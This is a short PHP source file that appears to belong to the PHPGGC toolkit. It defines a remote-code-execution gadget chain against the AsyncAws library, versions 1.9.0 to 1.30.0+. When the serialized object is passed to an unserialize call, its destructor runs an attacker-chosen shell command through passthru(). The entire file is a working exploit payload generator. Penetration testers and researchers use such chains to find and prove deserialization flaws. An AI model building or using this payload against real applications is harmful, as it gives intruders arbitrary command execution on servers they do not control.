<?php

namespace GadgetChain\AsyncAws;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.9.0 <= 1.30.0+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through passthru(). An exception is thrown after it has run.';

    public function generate(array $parameters)
    {
        $stream = new \AsyncAws\Core\Stream\CallableStream($parameters['command']);

        return new \AsyncAws\Core\Response([$stream, 'hash']);
    }
}
